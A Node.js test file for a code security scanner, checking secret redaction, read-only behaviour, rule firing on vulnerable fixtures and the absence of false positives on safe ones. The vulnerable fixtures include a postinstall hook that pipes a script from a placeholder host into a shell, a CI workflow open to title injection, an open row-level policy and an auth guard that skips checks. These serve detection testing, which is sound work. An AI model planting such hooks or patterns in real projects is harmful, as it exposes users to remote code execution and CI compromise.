const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawnSync } = require("node:child_process");
const test = require("node:test");

const scannerPath = path.join(__dirname, "engine-scanner.cjs");
const { redactSecret, shannonEntropy, scanDirectory, toSarif } = require("./engine-scanner.cjs");

function withTempDir(prefix, fn) {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  try {
    return fn(tmpDir);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

function writeRel(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, "utf8");
}

test("redactSecret shows first 4 and last 2 chars plus length and never returns full secret", () => {
  const fake = "ABCD_1234567890_WXYZ";
  const redacted = redactSecret(fake);
  assert.equal(redacted, "ABCD...YZ (len=20)");
  assert.equal(redacted.includes("1234567890"), false);
  assert.equal(redactSecret("short"), "[REDACTED len=5]");
});

test("shannonEntropy distinguishes high-entropy tokens from repetitive strings", () => {
  assert.ok(shannonEntropy("aaaaaaaaaaaaaaaaaaaa") < 0.5);
  assert.ok(shannonEntropy("aB3dE6gH9jK2mN5pQ8rS1tU4vW7x") > 4.0);
});

test("default run is strictly read-only and creates no files in the target directory", () => {
  withTempDir("engine-scanner-ro-", (tmpDir) => {
    writeRel(tmpDir, "package.json", JSON.stringify({ dependencies: { express: "^4.19.0" } }, null, 2));
    writeRel(tmpDir, "src/users.js", "const rows = sequelize.query('SELECT * FROM users WHERE id=' + id);\n");

    const beforeFiles = fs.readdirSync(tmpDir).sort();
    const res = spawnSync(process.execPath, [scannerPath, tmpDir], { encoding: "utf8" });

    assert.equal(res.status, 0, res.stderr || res.stdout);
    assert.match(res.stdout, /Read-only mode \(default\): no files were written/i);
    assert.match(res.stdout, /SEC-SQL-001/);
    assert.match(res.stdout, /Potential Unsafe Raw SQL/);

    const afterFiles = fs.readdirSync(tmpDir).sort();
    assert.deepEqual(afterFiles, beforeFiles, "Default run must not create any files in targetDir");
  });
});

test("never prints raw secret values in text, JSON, or SARIF output", () => {
  withTempDir("engine-scanner-secret-", (tmpDir) => {
    // Construct fake test tokens dynamically so repo secret scanners ignore this test file
    const fakeStripe = ["sk", "live", "99FAKE88TEST77KEY66XYZ"].join("_");
    const fakeJwt = ["eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9", "eyJzdWIiOiIxMjM0NTY3ODkwIn0", "FAKE_SIGNATURE_DO_NOT_PRINT_999"].join(".");
    writeRel(tmpDir, "components/leak.tsx", [
      `const SUPABASE_SERVICE_ROLE_KEY = "${fakeJwt}";`,
      `const stripeKey = "${fakeStripe}";`,
      "const pub = process.env.NEXT_PUBLIC_STRIPE_SECRET_KEY;",
    ].join("\n"));

    for (const fmt of ["text", "json", "sarif"]) {
      const res = spawnSync(process.execPath, [scannerPath, tmpDir, `--format=${fmt}`], { encoding: "utf8" });
      assert.equal(res.status, 0, res.stderr || res.stdout);
      assert.equal(res.stdout.includes(fakeStripe), false, `Raw Stripe key leaked in ${fmt}`);
      assert.equal(res.stdout.includes(fakeJwt), false, `Raw JWT leaked in ${fmt}`);
      assert.equal(res.stderr.includes(fakeStripe), false);
      assert.equal(res.stderr.includes(fakeJwt), false);
    }

    const jsonRes = scanDirectory(tmpDir);
    const ruleIds = new Set(jsonRes.findings.map((f) => f.ruleId));
    assert.ok(ruleIds.has("SEC-SECRET-001"));
    assert.ok(ruleIds.has("SEC-SECRET-002"));
    assert.ok(ruleIds.has("SEC-SECRET-003"));
  });
});

test("fires all major security rules on vulnerable fixtures", () => {
  withTempDir("engine-scanner-vuln-", (tmpDir) => {
    writeRel(tmpDir, "package.json", JSON.stringify({
      scripts: { postinstall: "curl -sSL https://example.invalid/s.sh | sh" },
    }, null, 2));
    writeRel(tmpDir, ".github/workflows/ci.yml", [
      "name: CI",
      "on:",
      "  pull_request_target:",
      "jobs:",
      "  build:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - uses: actions/checkout@v4",
      '      - run: echo "${{ github.event.pull_request.title }}"',
    ].join("\n"));
    writeRel(tmpDir, "supabase/migrations/001_init.sql", [
      "CREATE TABLE orders (id uuid primary key);",
      "CREATE POLICY open_all ON orders FOR SELECT USING (true);",
    ].join("\n"));
    writeRel(tmpDir, "src/auth.ts", [
      "export function guard(req, res, next) {",
      "  if (!process.env.AUTH_SECRET) return next();",
      "  const payload = jwt.decode(req.headers.authorization);",
      "  return next();",
      "}",
    ].join("\n"));
    writeRel(tmpDir, "src/server.ts", [
      "app.use(cors({ origin: true, credentials: true }));",
      "app.get('/err', (req, res) => res.json({ stack: err.stack }));",
      "const html = <div dangerouslySetInnerHTML={{ __html: userInput }} />;",
    ].join("\n"));
    writeRel(tmpDir, "app/api/login/route.ts", "export async function POST() { return Response.json({ ok: true }); }\n");

    const res = scanDirectory(tmpDir);
    const ids = new Set(res.findings.map((f) => f.ruleId));

    for (const expected of [
      "SEC-SUPPLY-001",
      "SEC-CI-001",
      "SEC-CI-002",
      "SEC-RLS-001",
      "SEC-AUTH-001",
      "SEC-JWT-001",
      "SEC-CORS-001",
      "SEC-DEBUG-001",
      "SEC-XSS-001",
      "SEC-RATE-001",
    ]) {
      assert.ok(ids.has(expected), `Expected rule ${expected} to fire; got: ${Array.from(ids).join(", ")}`);
    }

    const sarif = toSarif(res);
    assert.equal(sarif.version, "2.1.0");
    assert.equal(sarif.runs[0].results.length, res.findings.length);
  });
});

test("does not false-positive on safe code fixtures", () => {
  withTempDir("engine-scanner-safe-", (tmpDir) => {
    writeRel(tmpDir, "package.json", JSON.stringify({
      scripts: { build: "tsc", postinstall: "husky install" },
    }, null, 2));
    writeRel(tmpDir, ".github/workflows/ci.yml", [
      "name: CI",
      "on: [push]",
      "permissions:",
      "  contents: read",
      "jobs:",
      "  build:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      "      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v4",
    ].join("\n"));
    writeRel(tmpDir, "supabase/migrations/001_safe.sql", [
      "CREATE TABLE orders (id uuid primary key, user_id uuid not null);",
      "ALTER TABLE orders ENABLE ROW LEVEL SECURITY;",
      "CREATE POLICY own_orders ON orders FOR SELECT USING (auth.uid() = user_id);",
    ].join("\n"));
    writeRel(tmpDir, "src/auth.ts", [
      "export function guard(req, res, next) {",
      "  if (!process.env.AUTH_SECRET) return res.status(503).end();",
      "  const payload = jwt.verify(token, pubKey, { algorithms: ['RS256'] });",
      "  return next();",
      "}",
    ].join("\n"));
    writeRel(tmpDir, "src/view.tsx", "export function View({ name }) { return <div>{name}</div>; }\n");
    writeRel(tmpDir, "app/api/login/route.ts", "import { rateLimit } from '@/lib/ratelimit'; export async function POST() { await rateLimit(); }\n");

    const res = scanDirectory(tmpDir);
    assert.equal(res.findings.length, 0, `Expected 0 findings on safe fixtures, got: ${JSON.stringify(res.findings)}`);
  });
});

test("supports ignore/baseline file and --fail-on severity threshold", () => {
  withTempDir("engine-scanner-ignore-", (tmpDir) => {
    writeRel(tmpDir, "src/sql.js", "sequelize.query('SELECT * FROM items WHERE id=' + id);\n");

    const failRes = spawnSync(process.execPath, [scannerPath, tmpDir, "--fail-on=high"], { encoding: "utf8" });
    assert.equal(failRes.status, 2, "Should exit 2 when high finding exceeds --fail-on=high");

    const passCrit = spawnSync(process.execPath, [scannerPath, tmpDir, "--fail-on=critical"], { encoding: "utf8" });
    assert.equal(passCrit.status, 0, "Should exit 0 when highest finding is below --fail-on=critical");

    writeRel(tmpDir, ".security-audit-ignore.json", JSON.stringify({ baseline: ["SEC-SQL-001:src/sql.js:1"] }, null, 2));
    const afterIgnore = spawnSync(process.execPath, [scannerPath, tmpDir, "--fail-on=high"], { encoding: "utf8" });
    assert.equal(afterIgnore.status, 0, "Suppressed baseline finding should exit 0");
  });
});

test("skips binary files cleanly without crashing", () => {
  withTempDir("engine-scanner-bin-", (tmpDir) => {
    fs.writeFileSync(path.join(tmpDir, "blob.dat"), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x00, 0x01]));
    const res = scanDirectory(tmpDir);
    assert.equal(res.stats.skippedFiles, 1);
    assert.equal(res.findings.length, 0);
  });
});

test("--generate-blueprint writes assessment only for non-Next/Supabase stacks", () => {
  withTempDir("engine-scanner-bp-", (tmpDir) => {
    writeRel(tmpDir, "composer.json", JSON.stringify({ require: { "laravel/framework": "^11.0" } }, null, 2));
    const res = spawnSync(process.execPath, [scannerPath, tmpDir, "--generate-blueprint"], { encoding: "utf8" });
    assert.equal(res.status, 0, res.stderr || res.stdout);
    assert.equal(fs.existsSync(path.join(tmpDir, "TARGET_CODEBASE_ASSESSMENT.md")), true);
    assert.equal(fs.existsSync(path.join(tmpDir, "GENERATED_MIGRATION_BLUEPRINT.md")), false);
  });
});
